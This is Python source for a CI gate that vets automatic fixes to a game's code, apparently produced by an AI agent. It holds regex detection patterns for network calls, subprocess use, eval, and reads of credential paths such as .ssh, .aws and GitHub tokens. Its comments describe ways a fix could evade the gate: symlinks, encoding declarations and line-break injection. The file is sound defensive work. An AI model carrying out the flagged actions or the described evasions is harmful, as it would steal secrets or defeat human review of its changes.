MERKE_TYPER = ('js', 'json', 'css', 'svg', 'b64')   # (TYPER in tools/ci/byggmerke.mjs; the selftest holds them together)
MERKE_NAVN = re.compile(r'^[A-Za-z0-9_][A-Za-z0-9_.-]*(?:/[A-Za-z0-9_][A-Za-z0-9_.-]*)*$')


def merker(f, line, finnes, ulest=()):
    """[(fault, what)] of the build's marks on one added line of the file f. finnes(path): the path is a file (for @patch a
    folder) in the fix's tree; ulest: the files of the fix the gate has not read as text."""
    out = []
    rot = 'src/admin/' if f.startswith('src/admin/') else 'src/'
    for m in MERKE.finditer(line):
        slag, t = m.group(1), m.group(2).strip()
        vis = '@%s(%s)' % (slag, t[:80])
        if not m.group(3) or not MERKE_NAVN.match(t) or '..' in t.split('/'): out.append((True, 'byggemerket %s peker ikke på en vanlig sti under src/' % vis)); continue
        p = rot + t
        if slag == 'patch':
            if p != patchfil.DIR.rstrip('/'): out.append((True, 'byggemerket %s: notatene ligger i %s' % (vis, patchfil.DIR))); continue
        elif t.rsplit('.', 1)[-1] not in MERKE_TYPER or '.' not in t.rsplit('/', 1)[-1]: out.append((True, 'byggemerket %s er ikke en av typene bygget legger inn (%s)' % (vis, ', '.join(MERKE_TYPER)))); continue
        elif not finnes(p): out.append((True, 'byggemerket %s peker på en fil som ikke finnes i rettingens tre' % vis)); continue
        elif p in ulest: out.append((True, 'byggemerket %s peker på en fil i rettingen som porten ikke kan lese som tekst' % vis)); continue
        out.append((False, 'byggemerket %s i en ny linje legger %s inn i siden' % (vis, p)))
    return out


# ---------- the fix's own test code (steg 231, 11.12.2026) ----------
# The gate runs the fix's tests, so what they do is read as the game's code is (until this step only src/ was read): the added
# lines of every file under tests/. Tests run outside the browser's walls (Python and Node), so there is more to look for: the
# net, text run as code, other programs, the machine's environment and files outside the repository. An address of another
# host is a fault, as in src/; everything else is what the reading cannot decide, and makes the fix wait for Jonas (T_RISIKO: a
# test may have an honest reason, and the gate cannot tell). Measured on the 677 test files of the repository 11.12.2026, read
# as if each were new: 112 have a finding, most of them for subprocess, the environment and new Function. This is a tripwire, not a wall: Python can hide a call from any
# pattern. The wall is that the jobs that run the fix's code hold no secret and no token that can write (autofix.yml), and that
# the decision is taken in a job where none of it runs.
T_DATA = ('.json', '.txt', '.md', '.csv')   # (read by a test, never run by themselves)
T_URL = re.compile(r'https?://([^\s\'"`<>)\]]*)', re.I)
# our own hosts, this machine, and the names kept for tests and examples (RFC 2606 and 6761), which lead nowhere
T_VERT_OK = re.compile(r'(?:(?:www|test)\.)?detstorebla\.no|127\.0\.0\.1|localhost|(?:[a-z0-9-]+\.)*(?:test|example|invalid)|(?:[a-z0-9-]+\.)?example\.(?:com|org|net)', re.I)   # (the whole host: fullmatch, vert_av)
T_ENV_OK = re.compile(r'os\.environ\.(?:get|setdefault)\(\s*[\'"]KYST_[A-Z0-9_]+[\'"]|os\.environ\[\s*[\'"]KYST_[A-Z0-9_]+[\'"]\s*\]|process\.env\.KYST_[A-Z0-9_]+\b')
T_ENV = re.compile(r'\benviron\b|\bgetenv\b|process\.env\b|\bprocess\s*\[')
T_RISIKO = [
    # (not a fault as in src/: the tests here load the game's own files this way, new Function(readFileSync(...)) in the unit tests
    # and eval inside the text a browser test hands to the page, so the gate cannot tell an honest one from another)
    (re.compile(r'\beval\s*\(|(?<![.\w])exec\s*\(|(?<![.\w])compile\s*\(|__import__|\bimportlib\b|\brunpy\b|\bnew\s+Function\b|\bFunction\s*\(\s*[\'"`]'), 'tekst som kjøres som kode'),
    (T_ENV, 'leser maskinens miljøvariabler (annet enn KYST_*)'),
    (re.compile(r'subprocess|\bfrom\s+os\s+import\b(?!\s+path\s*$)|\bimport\s+os\s+as\b|\bos\.(?:system|popen|exec\w*|spawn\w*|fork\w*|kill\w*|startfile)\b|\.(?:system|popen)\s*\(|\bpty\b|\bctypes\b|\bcffi\b|\bmultiprocessing\b|'
                r'child_process|worker_threads|node:(?:vm|module|cluster|process|os|inspector|repl)\b|\bprocess\.(?:binding|dlopen|kill|mainModule)\b'), 'starter et annet program eller går utenom språkets vegger'),
    (re.compile(r'open_connection|start_server|create_connection|\b(?:from|import)\s+http\b|\burllib3?\b|\bimport\s+requests\b|\brequests\.\w+\s*\(|\bsocket\b|\bhttp\.(?:client|server)\b|\bhttpx\b|\baiohttp\b|\bftplib\b|\bsmtplib\b|\btelnetlib\b|\bxmlrpc\b|'
                r'\bwebsockets?\b|\bparamiko\b|node:(?:net|http|https|http2|dgram|tls|dns)\b'), 'snakker med nettet utenom nettleseren'),
    (re.compile(r'expanduser|\.home\s*\(|\bhomedir\b|[\'"`](?:~|/(?:proc|etc|home|root|var|sys|run|mnt|opt|usr|srv)(?:/|[\'"`]))|\.ssh\b|\.netrc|\.git\b|\.aws\b|\.npmrc|GITHUB_|ACTIONS_|RUNNER_|(?:\.\.[/\\]){3,}'), 'filer utenfor repoet'),
    (re.compile(r'\bimport\s*\((?!\s*[\'"](?:node:(?:fs|path|url|assert|zlib|crypto)|\.{1,2}/)[^\'"]*[\'"]\s*\))'), 'kode som hentes inn mens testen går'),
    (re.compile(r'\b(?:get|set|del)attr\s*\(|\bvars\s*\(|\bglobals\s*\(|\blocals\s*\(|\b__(?!file__|name__|main__|init__)\w+__\b|\bmarshal\b|\bpickle\b|\bbuiltins\b|\bsys\.modules\b|'
                r'\bcodecs\b|\bbytes\.fromhex\b|\\x[0-9a-fA-F]{2}|\bglobalThis\s*\[|\bReflect\b|\bconstructor\s*\(|\[\s*[\'"]constructor[\'"]\s*\]'), 'noe skanningen ikke kan se gjennom'),
]
T_OPP2 = re.compile(r'(?:\.\.[/\\]){2,}')            # (a file right in tests/: two levels up is out of the repository)
# (in Node a module can be named with or without «node:», so the test is the other way round: only these, and files by a relative path)
T_NODE_MODUL = re.compile(r'(?:\bfrom\s*|\bimport\s*|\brequire\s*\(\s*)[\'"`](?!(?:node:)?(?:fs|path|url|assert|zlib|crypto)(?:/promises)?[\'"`]|\.{1,2}/)|\bcreateRequire\b|\brequire\s*\((?!\s*[\'"`])')
T_NODE_NETT = re.compile(r'\bfetch\s*\(|XMLHttpRequest')   # (the unit tests run in Node, where fetch is the machine's own)


T_KODING = re.compile(r'^[ \t\f]*#.*?coding[:=][ \t]*(?!utf-?8\b)[-_.A-Za-z0-9]+', re.I)   # (PEP 263; any line: the gate does not count which line it is)


def test_code(f, line):
    """What an added line of a file under tests/ does that the gate must stop or cannot decide: [(fault, what)], fault True for
    what is never a test's business (another host), False for what waits for Jonas. The data files a test only reads
    (T_DATA) are left out; no line of code is."""
    # (every line, a comment too: «s = '''» and then «# ''' ; kode()» is code, and the gate reads line by line; NFKC as Python reads names)
    c = unicodedata.normalize('NFKC', line).strip(); py = f.lower().endswith('.py')
    if not c or f.lower().endswith(T_DATA): return []
    out = []
    for tekst in dict.fromkeys((c, line.strip())):   # (the normalised line and the raw one: a browser does not normalise an address)
        for m in T_URL.finditer(tekst):
            host, why = vert_av(m.group(1))
            if not why and T_VERT_OK.fullmatch(host): continue
            if why or re.match(r'[A-Za-z0-9]', m.group(1)): out.append((True, 'en adresse til en annen vert'))
            else: out.append((False, 'en adresse som settes sammen mens testen går'))
    for rx, what in T_RISIKO:
        if rx.search(T_ENV_OK.sub('', c) if rx is T_ENV else c): out.append((False, what))
    if f.count('/') == 1 and T_OPP2.search(c): out.append((False, 'filer utenfor repoet'))
    if not py and T_NODE_NETT.search(c): out.append((False, 'snakker med nettet utenom nettleseren'))
    if not py and T_NODE_MODUL.search(c): out.append((False, 'henter inn noe annet enn filer i repoet og Nodes fs, path, url, assert, zlib og crypto'))
    return list(dict.fromkeys(out))


def lagt_til(diff):
    """The added lines of a `git diff -U0` of one file, without the «+»."""
    out, hdr = [], True
    for l in diff.split('\n'):
        if l.startswith('@@'): hdr = False; continue
        if hdr or not l.startswith('+'): continue     # (hdr: «+++ b/…» is only before the first hunk; a line of code that starts with ++ is read)
        out.append(l[1:])
    return out


def skann(files, diff_of, finnes=lambda p: False, ulest=()):
    """(bad, risk) of the added code: 3 of the gate for src/, and the same reading of the fix's own tests (test_code). diff_of(f):
    the file's -U0 diff. Comment lines of a JS file and docs are left out: a source may be named there. The build's marks are read
    on every added line of src/, comments too (merker; finnes and ulest as there)."""
    bad, risk = [], []
    for f in files:
        if f.startswith('src/'):
            for l in lagt_til(diff_of(f)):
                for what in bad_code(l, f): (risk if what == SKY else bad).append('%s: %s: %s' % (f, what, l.strip()[:140]))
                for fault, what in merker(f, l, finnes, ulest): (bad if fault else risk).append('%s: %s: %s' % (f, what, l.strip()[:140]))
                # (the text tables lay their texts into the page as HTML: no tag, entity or escape in a text that is added)
                if f in risiko.TEKST_JS and risiko.tekst_feil(l, f): bad.append('%s: %s: %s' % (f, risiko.tekst_feil(l, f), l.strip()[:140]))
        elif f.startswith('tests/'):
            for l in lagt_til(diff_of(f)):
                # (Python and Node run what follows a lone CR as a line of its own; the gate's test jobs would have run it)
                if RAA[1][0].search(l): bad.append('%s: %s: %s' % (f, RAA[1][1], l.strip()[:140]))
                # (a coding line makes Python read the whole file in that coding: in unicode_escape or utf-7 a comment's «\\n» is a line break)
                if f.lower().endswith('.py') and T_KODING.search(l): bad.append('%s: en annen koding enn UTF-8 for en test i Python: %s' % (f, l.strip()[:140]))
                for fault, what in test_code(f, l):
                    if fault: bad.append('%s: %s: %s' % (f, what, l.strip()[:140]))
                    else: risk.append('testkoden %s: %s, og det kan ikke porten avgjøre selv: %s' % (f, what, l.strip()[:140]))
    return bad, risk


def lenker(raw):
    """Why the fix is stopped for a link or a submodule (the coordinator's check of steg 231, 11.12.2026), from `git diff --raw`
    rows: a file that is a symbolic link (mode 120000) or a submodule (160000) before or after the fix. A fix of the game never
    needs one, and a link in the tree is how a file written beside it lands somewhere else (a committed link gate.txt that
    pointed at the gate's own script had it emptied by the job's own redirect). A fault, not a risk to wait for."""
    out = []
    for l in raw:
        m = re.match(r'^:(\d{6}) (\d{6}) \S+ \S+ \S+\t(.+)$', l)
        if m and ({m.group(1), m.group(2)} & {'120000', '160000'}):
            out.append('%s er en %s: det har en automatisk retting aldri' % (m.group(3), 'undermodul' if '160000' in m.groups() else 'symlenke'))
    return out


def ut_ok(path):
    """'' when the gate may write its answer to path, else why not: never through a link, and never into the tree under test
    (the fix has filled that tree; a file written there with a fixed name can be a link of the fix's)."""
    if not path: return ''
    a = os.path.abspath(path)
    if os.path.islink(a): return '%s er en lenke' % path
    r, repo = os.path.realpath(os.path.dirname(a)) + os.sep, os.path.realpath(REPO) + os.sep
    if REPO != ROOT and r.startswith(repo): return '%s ligger inne i treet som prøves (%s)' % (path, REPO)
    return ''


VASK = re.compile('[\x00-\x1f\x7f-\x9f\u2028\u2029\ud800-\udfff]')


def vask(x, n=None):
    """x as text on one line: line breaks, control characters and lone surrogates made spaces (the coordinator's second check
    of steg 231). The gate's reasons carry text that the fix's own jobs wrote (a build's error, the unit tests' last line) and
    file names of the fix; with a line break in it such a text could write a line of its own into the gate's printout, and a
    lone surrogate stopped the gate half way through writing its answer."""
    # (and no backtick: the workflow lays the gate's printout in a code block of a comment, and three of them close the block)
    t = VASK.sub(' ', x if isinstance(x, str) else str(x)).replace('`', "'")
    return t if n is None else t[:n]


def skriv(*a):
    sys.stdout.write(vask(' '.join(str(x) for x in a)) + '\n')


def skriv_json(R, out):
    """R to the file out, whole or not at all: written to a file beside it and moved into place, in plain ASCII (nothing in R can
    stop the writing half way). A gate that falls over leaves no half answer."""
    d = os.path.dirname(os.path.abspath(out)); fd, tmp = tempfile.mkstemp(prefix='.gate-', dir=d)
    try:
        with os.fdopen(fd, 'w', encoding='ascii') as f: json.dump(R, f, ensure_ascii=True, indent=1)
        os.replace(tmp, out)
    except BaseException:
        try: os.remove(tmp)
        except OSError: pass
        raise


def les_kode(R, sha, kjoring):
    """The answer of a finished decision R for this commit in this run: 0 (out by itself, only with the whole proof, bevis), 3
    (ready, waits for Jonas: no fault and a risk), 1 (stopped for a fault). Anything else is 2: not the gate's answer for this
    commit and run, a file that is not whole, an answer that does not agree with itself."""
    a = R.get('avgjort') if isinstance(R, dict) else None
    if not (isinstance(a, dict) and SHA.fullmatch(sha or '') and kjoring and a.get('sha') == sha and str(a.get('kjoring')) == str(kjoring)): return 2
    k = a.get('kode')
    if type(k) is not int: return 2   # (false and 0.0 are equal to 0 in Python, and are not the gate's answer)
    if k == 0: return 0 if bevis(R, sha, kjoring) else 2
    if k == 3: return 3 if (R.get('klar') is True and not R.get('why') and R.get('risk') and R.get('ok') is False) else 2
    if k == 1: return 1 if (R.get('why') and R.get('ok') is False) else 2
    return 2


def avgjort_linje(sha, kjoring, kode):
    return 'AVGJORT sha=%s kjoring=%s kode=%d' % (sha, kjoring, kode)


def bevis(R, sha, kjoring):
    """Whether R is a decision this gate finished, for this commit, in this run, with a yes (the coordinator's check of steg 231):
    the workflow merges on this and not on an exit code. A gate that never ran (its script emptied, say) exits 0 and writes
    nothing; an answer laid there by someone else does not know the run."""
    a = R.get('avgjort') if isinstance(R, dict) else None
    return bool(isinstance(a, dict) and SHA.fullmatch(sha or '') and kjoring and a.get('sha') == sha and str(a.get('kjoring')) == str(kjoring)
                and type(a.get('kode')) is int and a.get('kode') == 0 and R.get('ok') is True and not R.get('why') and not R.get('risk'))


GAMMEL_NOTE = re.compile(r"^\s*\['[a-z0-9][a-z0-9-]*', '\d\d\.\d\d\.\d{4}', ")


def notater(files, finnes, tekst_av, liste, lagt_til_i_lista, idag=None):
    """(why, merk) of the fix's patch notes (steg 238). A file in the notes' folder that the fix adds or changes must be a note:
    text and nothing else (patchfil.les: the five fields, strings, no «<» or «>», limited lengths, the id the file's name), with an
    id the list in 07-patch.js has not, and with the time it was written after the date (the build reads a note without it as
    00:00; the gate asks for it rather than the build sorting by when a file came into the tree, which a build of a shallow clone
    or of the server's copy cannot know). Anything else there is a fault: the build lays these files into the page. finnes(f):
    the file is in the fix's tree (one it takes away is nothing to read); tekst_av(f): its text; liste: the text of 07-patch.js
    in the fix's tree; lagt_til_i_lista: the lines the fix adds to that file. merk: a new entry written the old way, straight
    into the list, is let through (pull requests opened before the step), and said."""
    why, merk = [], []
    for f in files:
        if not f.startswith(patchfil.DIR) or f == patchfil.DIR + 'LES.md' or not finnes(f): continue
        if not patchfil.er_notat(f): why.append('%s ligger i mappa for patchnotater, men er ikke en notatfil (<id>.json rett i mappa)' % f); continue
        try: e, w = patchfil.les(os.path.basename(f), tekst_av(f))
        except (UnicodeDecodeError, subprocess.CalledProcessError, RecursionError): e, w = None, 'fila kan ikke leses som tekst'
        if not e: why.append('patchnotatet %s er ikke et notat: %s' % (f, w))
        elif "['%s'," % e[0] in (liste or ''): why.append('patchnotatet %s har en id som alt står i lista i 07-patch.js' % f)
        elif len(e[1]) == 10: why.append('patchnotatet %s: datoen har ikke klokkeslettet notatet ble skrevet (tt:mm)' % f)
        # (a note dated ahead would stand on top of every later one; a day's slack for the clocks and the time zones)
        elif datetime.date(int(e[1][6:10]), int(e[1][3:5]), min(int(e[1][0:2]), 28)) > (idag or datetime.datetime.now(datetime.timezone.utc).date()) + datetime.timedelta(days=1) and int(e[1][0:2]) <= 31:
            why.append('patchnotatet %s er datert fram i tid (%s)' % (f, e[1][:10]))
    if any(GAMMEL_NOTE.match(l) for l in lagt_til_i_lista or []):
        merk.append('patchnotatet er skrevet som en ny oppføring rett i 07-patch.js. Det går, men to slike kolliderer når de flettes: '
                    'et nytt notat skrives som en egen fil, %s<id>.json (LES.md i mappa)' % patchfil.DIR)
    return why, merk


def unit_own_any(files):
    return any(f.startswith('tests/unit/') and f != 'tests/unit/run.mjs' for f in files)


def results(text):
    """OK/FEIL/LES per test from run.py's summary lines."""
    out = {}
    for l in text.splitlines():
        m = re.match(r'^(OK|FEIL|LES)\s+(\S+)\s+\d+ s', l)
        if m: out[m.group(2)] = m.group(1)
    return out


def unlisted(names):
    """The tests in none of tests/run.py's lists: a fix's new test (it cannot add it to run.py, DENY). run.py would run it as one that
    does not look at 3D (KYST_LITE=1, the game with #no3d), and a test of the 3D view then never draws a frame and is red with the fix
    and without it (kartminne in #158, 20.11.2026). They run as their author ran them: with 3D (run.py --3d)."""
    known = set(RUN.D3) | set(RUN.LITE) | set(RUN.SOLO) | set(RUN.DRAWS3D)
    return [n for n in names if n not in known]


def run_tests(root, names, env=None):
    if not names: return {}, ''
    out, log = {}, ''
    new = unlisted(names)
    for group, extra in (([n for n in names if n not in new], []), (new, ['--3d'])):
        if not group: continue
        p = subprocess.run([sys.executable, os.path.join(root, 'tests', 'run.py'), 'smoke'] + group + extra, cwd=root, capture_output=True, text=True,
                           env=dict(os.environ, **(env or {})))
        out.update(results(p.stdout)); log += p.stdout[-6000:]
    return out, log[-6000:]


def bevis_pa_bygg(root, R, dist, kjor=None):
    """The boot test and the fix's own red-first tests run on another build of the same tree (dist: the build made as the
    production is, for the trial on /auto/), each as the gate ran it in the test jobs: (green, the lines to print). The names
    go through run_tests, the one place that decides how a test is run: a test in none of tests/run.py's lists, which a fix's
    new test is, runs with 3D as its author ran it. Until this the workflow called tests/run.py itself, without --3d, and a
    fix whose proof was a new 3D test was red here on every check that needs the picture and never went out alone (#536,
    11.12.2026: vardetest «uten 3D · 2 OK» and FEIL on the rest). The last line is the count; a run's own count is not passed
    on, so « 0 FEIL» stands there only when every test was green."""
    # (the proofs when R is a decision; when it is a plan, steg 239, every test the fix wrote or changed, which is what a proof can
    # be: the build and its tests then run beside the other tests, before anyone knows which of them is the proof)
    # (round 11 of the check of the step: what cannot be read or run makes the trial red, never an empty proof. A plan that is not
    # an object with the tests, a proof that is not a list of texts, and a name that cannot be run, were each dropped without a
    # word; only the boot test ran, and the trial was green)
    t = R.get('tests') if isinstance(R, dict) else None
    feil = []
    if not isinstance(t, dict): t = {}; feil.append('planen har ikke testene (ikke et objekt med «tests»)')
    kand = t['bevis'] if 'bevis' in t else t.get('own_names') or []
    if not isinstance(kand, list) or not all(isinstance(n, str) for n in kand): feil.append('bevisene er ikke en liste av testnavn'); kand = []
    elif 'bevis' not in t and t.get('unit_own'): kand = kand + ['unit']
    feil += ['beviset «%s» er ikke et testnavn som kan kjøres (bokstaver, tall og understrek)' % vask(n, 60) for n in kand if not re.fullmatch(r'[A-Za-z0-9_]+', n)]
    names = list(dict.fromkeys(['boottest'] + [n for n in kand if re.fullmatch(r'[A-Za-z0-9_]+', n)]))
    res, log = (kjor or run_tests)(root, names, {'KYST_DIST': dist})
    lines = [l for l in log.split('\n') if l.strip() and not re.search(r'\d+ OK, \d+ FEIL', l)]
    lines += ['FEIL ' + f for f in feil]
    lines += ['%-4s %s (på bygget %s)' % (res.get(n) or 'FEIL', n, dist) for n in names]
    ok = sum(1 for n in names if res.get(n) in GREEN)
    lines.append('%d OK, %d FEIL av %d på det samme bygget: %s' % (ok, len(names) - ok + len(feil), len(names) + len(feil), ' '.join(names)))
    return ok == len(names) and not feil, lines, names


KYST = False   # --kyst: the builds the gate tests have the whole coast's map packs (the workflow's test jobs)
GAME = os.path.join('tools', 'map', 'out', 'game')


def kyst_til(root, hent):
    """The whole coast's map packs for the build in root (tools/map/out/game/manifest.json, which build.mjs takes when it is
    there): '' when they are there, else why not. Not there yet: fetched with hent(root) (tools/map/game.py). Each tree fetches
    its own (the working branch's worktree too): game.py builds the packs from the tree's own src/data/map and pins, so one
    tree's packs are not another's. Seen on PR #536, 11.12.2026 (run 48773673635): the gate built with Senja only, so vardetest,
    which looks at Møre, Bergen, Bodø and Hammerfest, was red with the fix and without it, and the fix was stopped for its own
    test. Everything in the game is for the whole coast (CLAUDE.md), so the tests of a fix are too."""
    man = os.path.join(root, GAME, 'manifest.json')
    if os.path.isfile(man): return ''
    err = hent(root)
    if err: return err
    return '' if os.path.isfile(man) else 'tools/map/game.py skrev ingen kartpakker (manifest.json mangler)'


def dtm_pinnet(root):
    """Whether the tree's builds take the detail map at all (tools/map/kart-release.json names a "dtm" release)."""
    try: return bool(json.load(open(os.path.join(root, 'tools', 'map', 'kart-release.json'), encoding='utf-8')).get('dtm'))
    except (OSError, ValueError, AttributeError): return False


def kyst_utskrift(text, dtm=True):
    """'' when game.py's last line says the packs are whole, else why not: the detail map's packs ('dtm') must be among them
    when the tree has it pinned (dtm), unless KYST_DTM=0 asked for none (tools/map/release.py only warns when their download fails, and one machine would then test
    with the detail map and another without)."""
    last = next((l for l in reversed(text.splitlines()) if l.strip().startswith('{')), '')
    try: kinds = json.loads(last).get('kinds') or {}
    except ValueError: return 'tools/map/game.py sa ikke hva den skrev'
    if dtm and os.environ.get('KYST_DTM') != '0' and 'dtm' not in kinds: return 'detaljkartets pakker (dtm) mangler, enda treet har detaljkartet pinnet: nedlastingen feilet'
    return '' if kinds else 'tools/map/game.py skrev ingen kartpakker'


def hent_kyst(root):
    p = subprocess.run([sys.executable, os.path.join('tools', 'map', 'game.py')], cwd=root, capture_output=True, text=True)
    return kyst_utskrift(p.stdout, dtm_pinnet(root)) if p.returncode == 0 else (p.stderr or p.stdout)[-300:]


def bygg_kyst(text):
    """Whether build.mjs's output says it took the whole coast's packs (its own line), not Senja's from src/data/map."""
    return 'the whole coast' in text


def build(root):
    """'' when node build.mjs in root holds, else the end of its errors. With --kyst the whole coast's map packs first."""
    if KYST:
        e = kyst_til(root, hent_kyst)
        if e: return 'kartpakkene for hele kysten kunne ikke hentes: ' + e
    b = subprocess.run(['node', 'build.mjs'], cwd=root, capture_output=True, text=True)
    if KYST and b.returncode == 0 and not bygg_kyst(b.stdout): return 'bygget tok ikke kartpakkene for hele kysten (bare Senja): testene ville gått på det lille bygget'
    return '' if b.returncode == 0 else (b.stderr or b.stdout)[-300:]


def unit(root):
    """(green, the last line) of the unit tests in root."""
    u = subprocess.run(['node', os.path.join(root, 'tests', 'unit', 'run.mjs')], cwd=root, capture_output=True, text=True)
    return u.returncode == 0, (u.stdout.strip().splitlines() or [''])[-1][:200]


def check(base, kontroll=None, pr=None):
    """1-3: the risk, the files, the size and the added code, and which tests cover the change. R as the gate writes it."""
    # why: faults (the fix is wrong or not a fix); risk: what only Jonas lets out (18.11.2026). The tests run when there are no faults,
    # also when the risk stops it, so a `middels` or `hoy` fix comes to Jonas tested, ready for his one click
    R = {'ok': False, 'why': [], 'risk': [], 'files': [], 'lines': 0, 'bad': [], 'tests': {}}
    mb = git('merge-base', 'HEAD', base).strip()
    files = [f for f in git('diff', '--name-only', '--no-renames', mb, 'HEAD').split('\n') if f]
    R['files'] = files
    # 0. the risk (tools/ci/risiko.py): only `lav` goes out by itself; `middels` and `hoy` wait for Jonas' click
    rk = risiko.from_git(base, 'HEAD', REPO, SHOT); R['risiko'] = rk
    # (10) a fix of a test that is wrong itself: never lav, whatever its lines, so both checks are always asked
    st = dict(reversed(l.split('\t')) for l in git('diff', '--name-status', '--no-renames', mb, 'HEAD').split('\n') if l.count('\t') == 1)
    TR = R['testretting'] = testretting(st, lambda f: subprocess.run(['git', 'show', 'HEAD:' + f], cwd=REPO, capture_output=True, check=True).stdout.decode('utf-8'))
    if TR:
        R['why'] += ['beviset %s: %s' % (TR['bevis'], w) for w in TR['feil']]
        if rk['klasse'] == risiko.LAV: rk['klasse'] = risiko.MIDDELS; rk['grunner'] = [{'fil': 'tests/%s.py' % TR['test'], 'klasse': risiko.MIDDELS, 'hvorfor': 'en test som fantes fra før, er endret'}]
        rk['css_tekst'] = False
    # 1. the files
    for f in files:
        if not ALLOW.match(f) or DENY.match(f): R['risk'].append('filen %s er ikke en automatisk retting får endre' % f)
    if not files: R['why'].append('ingen endringer')
    R['why'] += lenker(git('diff', '--raw', '--no-renames', mb, 'HEAD').split('\n'))
    R['why'] += git_filer(files)
    # the patch notes in files of their own (steg 238): text and nothing else, or the fix is stopped
    def vis(f): return _dek(subprocess.run(['git', 'show', 'HEAD:' + f], cwd=REPO, capture_output=True, check=True).stdout)
    finnes = lambda f: subprocess.run(['git', 'cat-file', '-e', 'HEAD:' + f], cwd=REPO, capture_output=True).returncode == 0
    nw, R['merk'] = notater(files, finnes, vis, vis(patchfil.LISTE) if finnes(patchfil.LISTE) else '',
                            lagt_til(git('diff', '-U0', '--no-renames', mb, 'HEAD', '--', patchfil.LISTE)) if patchfil.LISTE in files else [])
    R['why'] += nw
    # 2. the size (the screenshots apart, shot_ok)
    added = set(f for f in git('diff', '--name-only', '--no-renames', '--diff-filter=A', mb, 'HEAD').split('\n') if f)
    R['lines'], R['shots'], bad_shots = size_of(git('diff', '--numstat', '--no-renames', mb, 'HEAD').split('\n'), added, shot_ok)
    R['why'] += bad_shots
    if len(R['shots']) > SHOT_N: R['why'].append('%d skjermbilder, grensen er %d' % (len(R['shots']), SHOT_N))
    # (a test may be added to, never cut: a fix that makes a test green by taking a check out is not a fix)
    for l in git('diff', '--numstat', '--no-renames', '--diff-filter=MD', mb, 'HEAD', '--', 'tests/').split('\n'):
        p = l.split('\t')
        if len(p) == 3 and p[1] != '0' and not TR: R['why'].append('testen %s har fått linjer fjernet (%s)' % (p[2], p[1]))
    # the risk class with the size: lav and small, or middels within its budget with the check's yes (G2); GitHub is asked only when
    # the answer hangs on it
    if rk['klasse'] == risiko.MIDDELS and kontroll is None and pr and middels_on() and rk['budsjett']['ok']:
        kontroll = annen_commit(hent_kontroll(pr), git('rev-parse', 'HEAD').strip())
    if TR: kontroll = test_kontroll(kontroll)
    R['kontroll'] = kontroll
    R['risk'] = risk_of(rk, R['lines'], len(files), kontroll, middels_on()) + R['risk']
    # the FAQ follows the mechanics (G3): read from the gate's own tree (ROOT), the diff from the tree under test
    try: faq = open(os.path.join(ROOT, faqsjekk.FAQ), encoding='utf-8').read()
    except OSError: faq = ''
    R['faq'] = faq_risk(files, faq, {f: git('diff', '-U0', '--no-renames', mb, 'HEAD', '--', f) for f in files if f in faqsjekk.MEKANIKK})
    R['risk'] += R['faq']
    # 3. what the added code does (comments and docs are left out: a source may be named there)
    # (steg 231: and what the fix's own tests do, test_code; the gate runs them)
    # (the build's marks: whether a target is in the fix's tree, a file or for the notes a folder; and the files git calls binary)
    i_treet = lambda p: subprocess.run(['git', 'cat-file', '-e', 'HEAD:' + p], cwd=REPO, capture_output=True).returncode == 0
    ulest = [l.split('\t')[2] for l in git('diff', '--numstat', '--no-renames', mb, 'HEAD').split('\n') if l.startswith('-\t-\t')]
    R['bad'], funn = skann(files, lambda f: git('diff', '-U0', '--no-renames', mb, 'HEAD', '--', f), i_treet, ulest)
    # (4 of round 2: a file of the game or of the tests that git calls binary is one the gate has not read. Until now it only waited,
    # for its size, 1998 lines. The pictures a fix may add are in docs/pr/, outside both)
    R['why'] += ['%s kan ikke leses som tekst (git kaller den binær), og porten slipper ikke noe den ikke har lest' % f for f in ulest if f.startswith(('src/', 'tests/'))]
    R['risk'] += funn[:12]
    if R['bad']: R['why'].append('kode som ikke hører hjemme i en automatisk retting (%d linjer)' % len(R['bad']))
    # the tests that cover the change (the gate's own copy of COVER; the fix cannot change tests/run.py, DENY), and the fix's own
    names = []
    for f in files:
        if f in RUN.COVER: names += RUN.COVER[f]
        elif f.startswith('tests/') and f.count('/') == 1 and f.endswith('.py') and not os.path.basename(f).startswith('_') and f != 'tests/run.py':
            names.append(os.path.basename(f)[:-3])   # a test the fix wrote or changed, also one not in run.py's lists yet (18.11.2026)
        elif f.startswith('src/'): names.append('trip2')
    names = list(dict.fromkeys(n for n in names if os.path.exists(os.path.join(REPO, 'tests', n + '.py'))))
    own = [f for f in files if f.startswith('tests/') and (f.endswith('.py') or f.startswith('tests/unit/'))
           and not os.path.basename(f).startswith('_') and f not in ('tests/run.py', 'tests/unit/run.mjs') and os.path.isfile(os.path.join(REPO, f))]
    own_names = [n for n in names if 'tests/%s.py' % n in own]
    # the 3D tests are not run for a fix of risk lav (uten_3d); they stand in the week's regression
    names, d3_ute = uten_3d(names, own_names, rk['klasse'], set(RUN.D3))
    names = [n for n in dekk_igjen(files, RUN.COVER, names) if os.path.exists(os.path.join(REPO, 'tests', n + '.py'))]
    R['tests'] = {'names': names, 'own': own, 'own_names': own_names, 'unit_own': unit_own_any(files), 'd3_ute': d3_ute}
    if TR: R['tests']['mutasjon'] = TR['bevis']
    return R


def split(R):
    """The machines for the PR's tests (tools/regresjon/deler.py fordel), and one for the fix's own on the working branch."""
    t = R['tests']; parts = []
    names, base = mangler(R, R.get('lagret'))   # (7b: what the kept results answer is not run again)
    for i, p in enumerate(deler.fordel(names, DELER)): parts.append({'navn': 'pr-%d' % (i + 1), 'tester': ' '.join(p), 'base': 'nei'})
    if base: parts.append({'navn': 'base', 'tester': ' '.join(t['own_names']), 'base': 'ja'})
    return parts


# ---------- what is known is not run again (steg 228) ----------
LAGRET_V = 2   # (2: the gate's builds have the whole coast, --kyst; a result of a build with Senja only is never used)
# Whether results kept for the same commit of the PR are used when the working branch has moved since. False: only for exactly the
# same commit and the same base (docs/planer/start/228.md, «Ferdig når» 2). True: the results of the PR's own build (which is built
# and tested as it is, not merged with the working branch, so the base cannot change them) are used for the same commit whatever
# the base, and everything that hangs on the base (the fix's own tests on the working branch, a red test there, a test new to the
# cover list) is run again as before. Measured 27.11-11.12.2026: False would have hit 1 of 80 runs (68 minutes), True 21 (about
# 1 180). On from 11.12.2026 (the coordinator's answer for Jonas, «A»: nothing that is used again could have come out differently
# for the base having moved, so it is what he asked for, «samme commit testes ikke to ganger», and not a weaker gate). False is the
# letter of docs/planer/start/228.md, one line away.
# What a kept answer is bound to: the PR's commit (so the test's own file, tests/run.py and the game as they were in that commit:
# the PR's build runs the PR's own tests/run.py) and how the gate ran it (kjort_som: with --3d or not, which the working branch's
# lists decide, and the time factor). A test the gate would run another way now is run again.
LAGRET_ANNEN_BASE = True
SHA = re.compile(r'^[0-9a-f]{40}$')
